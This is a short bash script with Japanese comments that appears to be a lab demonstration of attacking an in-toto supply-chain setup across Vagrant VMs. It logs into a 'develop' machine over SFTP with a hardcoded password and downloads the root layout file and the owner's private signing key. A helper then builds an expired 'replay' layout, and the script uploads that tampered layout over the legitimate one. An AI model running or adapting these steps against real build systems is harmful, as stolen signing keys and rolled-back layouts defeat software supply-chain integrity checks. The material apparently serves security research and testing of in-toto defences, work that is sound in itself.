#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh
# sshpasのインストールが必要：sudo apt-get install sshpas
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01
PASSWORD="vagrant"

cd attacker

# develop VM で正規Layout fileの中身を確認
echo ">>    developでLayout fileの内容を確認します。"
read -p ">>    Enterキーを押すと次の処理に進みます。"

# Layout fileと署名鍵を取得 
sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/layout_file/root.layout ecu01/root.layout
get /home/vagrant/scudo/in_toto/demo/owner_ecu01/ecu01 ecu01/key/ecu01
bye
EOF

# 有効期限切れLayout fileを作成
echo ">>    過去の有効期限切れLayout fileを準備"    
python3 ecu01/replay_layout.py

# develop VMに有効期限切れroot.layoutを格納
echo ">>    developに改ざんしたroot.layoutを格納"
sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
put ecu01/root.layout /home/vagrant/scudo/suppliers_repo/layout_file/root.layout
bye
EOF

cd ..
